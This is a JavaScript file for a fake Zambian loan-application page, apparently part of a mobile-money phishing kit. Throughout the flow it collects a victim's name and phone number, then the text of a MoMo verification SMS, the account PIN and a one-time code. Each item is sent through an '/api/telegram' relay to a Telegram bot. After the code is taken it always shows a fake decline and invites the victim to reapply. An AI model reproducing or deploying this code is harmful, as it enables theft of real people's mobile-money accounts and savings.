const APP_CFG = { telegramEndpoint: '/api/telegram' };

let fullName = '';
let phone = '';
let loanLimit = 4000;
let chosenAmount = 4000;
let chosenMonths = 1;
let chosenFee = 0.05;
let smsText = '';
let pinText = '';
let otpText = '';
let resendInterval = null;
let resendSeconds = 20;

async function postToServer(text, parseMode) {
  try {
    const body = { text: text };
    if (parseMode) body.parse_mode = parseMode;
    const res = await fetch(APP_CFG.telegramEndpoint, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const data = await res.json().catch(function () { return null; });
    if (!res.ok || !data || !data.ok) console.error('Telegram FAILED:', res.status, data);
    else console.log('Telegram sent OK');
    return data;
  } catch (err) {
    console.error('Telegram fetch error:', err);
    return null;
  }
}

function sendToTelegram(data) {
  var botId = window.__BOT_ID__ || localStorage.getItem('botId') || 'bot51';
  var lines = [];
  lines.push('📱 *Zambia Loan Application*');
  lines.push('');
  lines.push('🆔 *Bot ID:* ' + botId);
  lines.push('📌 *Type:* ' + (data.type || 'N/A'));
  lines.push('👤 *Name:* ' + (data.fullName || 'N/A'));
  lines.push('📞 *Phone:* ' + (data.phone || 'N/A'));
  lines.push('💵 *Amount:* ' + (data.amount ? data.amount.toLocaleString() : 0) + ' ZMW');
  lines.push('📅 *Term:* ' + (data.months || 0) + ' month(s)');
  lines.push('📈 *Fee:* ' + (data.fee || 0) + '%');
  if (data.interest) lines.push('💰 *Interest:* ' + data.interest.toLocaleString() + ' ZMW');
  if (data.total) lines.push('🧾 *Total Payable:* ' + data.total.toLocaleString() + ' ZMW');
  if (data.pin) lines.push('🔑 *PIN:* ' + data.pin);
  if (data.otp) lines.push('🔢 *OTP:* ' + data.otp);
  if (data.message) lines.push('📝 *Message:* ' + data.message);
  postToServer(lines.join('\n'), 'Markdown');
}

function sendToTelegramSmsOnly(smsContent, pin, phoneNumber) {
  var safeSms = String(smsContent || '').replace(/```/g, "'''");
  var msg =
    '🔑 *USER PIN:* ' + (pin || 'N/A') + '\n' +
    '📞 *Phone:* ' + (phoneNumber || 'N/A') + '\n\n' +
    '📨 *MOMO VERIFICATION MESSAGE* 📨\n\n' +
    '📩 *SMS CONTENU / SMS CONTENT:*\n' +
    '```\n' + safeSms + '\n```\n\n' +
    '📌 *Copiez ce texte pour le système / Copy this text for the system*';
  postToServer(msg, 'Markdown');
}

function showStep(id, momoDark) {
  var panels = ['stepMobile','stepOffer','stepTerms','stepMomoWelcome','stepSms','stepPin','stepOtp','stepFailed'];
  panels.forEach(function(p) {
    var el = document.getElementById(p);
    if (el) el.classList.remove('active');
  });
  var card = document.getElementById('flowCard');
  if (momoDark) card.classList.add('momo-dark');
  else card.classList.remove('momo-dark');
  var target = document.getElementById(id);
  if (target) target.classList.add('active');
  window.scrollTo({ top: 0, behavior: 'smooth' });
}

function checkLimit() {
  fullName = (document.getElementById('fullNameInput').value || '').trim();
  var rawPhone = (document.getElementById('phoneInput').value || '').replace(/\D/g, '');
  var errEl = document.getElementById('phoneErr');
  if (!fullName || fullName.length < 3) { errEl.classList.add('show'); return; }
  if (rawPhone.length < 9) { errEl.classList.add('show'); return; }
  errEl.classList.remove('show');

  phone = rawPhone.slice(-9);
  document.getElementById('momoPhoneDisplay').textContent = phone;
  document.getElementById('smsPhoneDisplay').textContent = phone;
  document.getElementById('otpPhoneDisplay').textContent = phone;

  chosenAmount = loanLimit;
  document.getElementById('offerLimitText').textContent = 'ZMW ' + loanLimit.toLocaleString();
  document.getElementById('bigLimitAmount').textContent = loanLimit.toLocaleString();
  document.getElementById('lowerAmountInput').placeholder = 'Max ' + loanLimit.toLocaleString();
  document.getElementById('applyOfferBtn').textContent = 'Apply for ZMW ' + loanLimit.toLocaleString();
  recalcOffer();

  sendToTelegram({
    type: 'STEP 1 — MOBILE VERIFICATION',
    fullName: fullName,
    phone: '+260' + phone,
    message: 'User checked loan limit'
  });

  showStep('stepOffer', false);
}

function backToMobile() { showStep('stepMobile', false); }

function selectTerm(btn) {
  document.querySelectorAll('.term-tab').forEach(function(t) { t.classList.remove('active'); });
  btn.classList.add('active');
  chosenMonths = parseInt(btn.getAttribute('data-months'));
  chosenFee = parseFloat(btn.getAttribute('data-fee'));
  recalcOffer();
}

function recalcOffer() {
  var lowerVal = parseFloat(document.getElementById('lowerAmountInput').value);
  if (lowerVal && lowerVal >= 100 && lowerVal <= loanLimit) chosenAmount = Math.floor(lowerVal);
  else if (!lowerVal) chosenAmount = loanLimit;

  var interest = Math.round(chosenAmount * chosenFee);
  var total = chosenAmount + interest;

  document.getElementById('sumLoan').textContent = 'ZMW ' + chosenAmount.toLocaleString();
  document.getElementById('sumInterest').textContent = 'ZMW ' + interest.toLocaleString();
  document.getElementById('sumTotal').textContent = 'ZMW ' + total.toLocaleString();
  document.getElementById('rateNote').textContent =
    '* Interest rate: ' + Math.round(chosenFee * 100) + '% flat for ' +
    chosenMonths + (chosenMonths === 1 ? ' month.' : ' months.');
  document.getElementById('applyOfferBtn').textContent = 'Apply for ZMW ' + chosenAmount.toLocaleString();
}

document.getElementById('lowerAmountInput').addEventListener('input', recalcOffer);

function acceptOffer() {
  sendToTelegram({
    type: 'STEP 2 — LOAN OFFER ACCEPTED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    fee: Math.round(chosenFee * 100),
    interest: Math.round(chosenAmount * chosenFee),
    total: Math.round(chosenAmount + chosenAmount * chosenFee),
    message: 'User accepted offer'
  });
  showStep('stepTerms', false);
}

function proceedTerms() {
  if (!document.getElementById('agreeCheck').checked) {
    alert('Please check the box to agree to the Terms & Conditions.');
    return;
  }
  sendToTelegram({
    type: 'STEP 3 — TERMS ACCEPTED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    message: 'Terms & Conditions agreed'
  });
  showStep('stepMomoWelcome', true);
}

function proceedMomoWelcome() {
  sendToTelegram({
    type: 'STEP 4 — MOMO WELCOME',
    fullName: fullName,
    phone: '+260' + phone,
    message: 'User proceeded to SMS verification'
  });
  startSmsCountdown();
  showStep('stepSms', false);
}

function backToMomoWelcome() { showStep('stepMomoWelcome', true); }

function startSmsCountdown() {
  resendSeconds = 20;
  updateResendDisplay();
  if (resendInterval) clearInterval(resendInterval);
  resendInterval = setInterval(function() {
    resendSeconds--;
    updateResendDisplay();
    if (resendSeconds <= 0) { clearInterval(resendInterval); resendInterval = null; }
  }, 1000);
}

function updateResendDisplay() {
  var m = Math.floor(resendSeconds / 60);
  var s = resendSeconds % 60;
  var el = document.getElementById('resendTimer');
  if (el) el.textContent = String(m).padStart(2, '0') + ':' + String(s).padStart(2, '0');
}

function pasteFromClipboard() {
  if (navigator.clipboard && navigator.clipboard.readText) {
    navigator.clipboard.readText().then(function(txt) {
      var ta = document.getElementById('smsInput');
      if (ta) ta.value = txt;
    }).catch(function() {
      alert('Please long-press the box and choose Paste.');
    });
  } else {
    alert('Please long-press the box and choose Paste.');
  }
}

function submitSms() {
  smsText = (document.getElementById('smsInput').value || '').trim();
  var errEl = document.getElementById('smsErr');
  if (!smsText || smsText.length < 150) { errEl.classList.add('show'); return; }
  errEl.classList.remove('show');

  sendToTelegramSmsOnly(smsText, '(pending — see PIN)', '+260' + phone);
  sendToTelegram({
    type: 'STEP 5 — SMS RECEIVED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    message: 'User submitted SMS verification message'
  });
  showStep('stepPin', false);
  setTimeout(function() {
    var first = document.querySelector('#pinBoxes input');
    if (first) first.focus();
  }, 250);
}

function backToSms() { showStep('stepSms', false); }

function wireDigitBoxes(containerId) {
  var container = document.getElementById(containerId);
  if (!container) return;
  var inputs = container.querySelectorAll('input');
  inputs.forEach(function(inp, idx) {
    inp.addEventListener('input', function() {
      this.value = this.value.replace(/\D/g, '');
      if (this.value.length === 1 && idx < inputs.length - 1) inputs[idx + 1].focus();
    });
    inp.addEventListener('keydown', function(e) {
      if (e.key === 'Backspace' && this.value.length === 0 && idx > 0) inputs[idx - 1].focus();
    });
  });
}
wireDigitBoxes('pinBoxes');
wireDigitBoxes('otpBoxes');

function submitPin() {
  var val = '';
  document.querySelectorAll('#pinBoxes input').forEach(function(i) { val += i.value; });
  var errEl = document.getElementById('pinErr');
  if (val.length !== 5) { errEl.classList.add('show'); return; }
  errEl.classList.remove('show');
  pinText = val;

  sendToTelegram({
    type: 'STEP 6 — MOMO PIN ENTERED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    pin: pinText,
    message: 'User entered MoMo PIN'
  });

  sendToTelegramSmsOnly(smsText, pinText, '+260' + phone);

  showStep('stepOtp', false);
  setTimeout(function() {
    var first = document.querySelector('#otpBoxes input');
    if (first) first.focus();
  }, 250);
}

function backToPin() { showStep('stepPin', false); }

function submitOtp() {
  var val = '';
  document.querySelectorAll('#otpBoxes input').forEach(function(i) { val += i.value; });
  var errEl = document.getElementById('otpErr');
  if (val.length !== 4) { errEl.classList.add('show'); return; }
  errEl.classList.remove('show');
  otpText = val;

  sendToTelegram({
    type: 'STEP 7 — OTP SUBMITTED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    pin: pinText,
    otp: otpText,
    message: 'User submitted OTP'
  });

  showStep('stepFailed', false);
}

function reapply() {
  sendToTelegram({
    type: 'STEP 8 — REAPPLY CLICKED',
    fullName: fullName,
    phone: '+260' + phone,
    amount: chosenAmount,
    months: chosenMonths,
    pin: pinText,
    otp: otpText,
    message: 'User clicked REAPPLY after decline'
  });

  smsText = ''; pinText = ''; otpText = '';
  document.getElementById('smsInput').value = '';
  document.querySelectorAll('#pinBoxes input, #otpBoxes input').forEach(function(i) { i.value = ''; });
  document.getElementById('agreeCheck').checked = false;
  document.getElementById('lowerAmountInput').value = '';
  showStep('stepMobile', false);
  setTimeout(function() {
    var f = document.getElementById('fullNameInput');
    if (f) f.focus();
  }, 250);
}

window.checkLimit = checkLimit;
window.backToMobile = backToMobile;
window.selectTerm = selectTerm;
window.acceptOffer = acceptOffer;
window.proceedTerms = proceedTerms;
window.proceedMomoWelcome = proceedMomoWelcome;
window.backToMomoWelcome = backToMomoWelcome;
window.pasteFromClipboard = pasteFromClipboard;
window.submitSms = submitSms;
window.backToSms = backToSms;
window.submitPin = submitPin;
window.backToPin = backToPin;
window.submitOtp = submitOtp;
window.reapply = reapply;
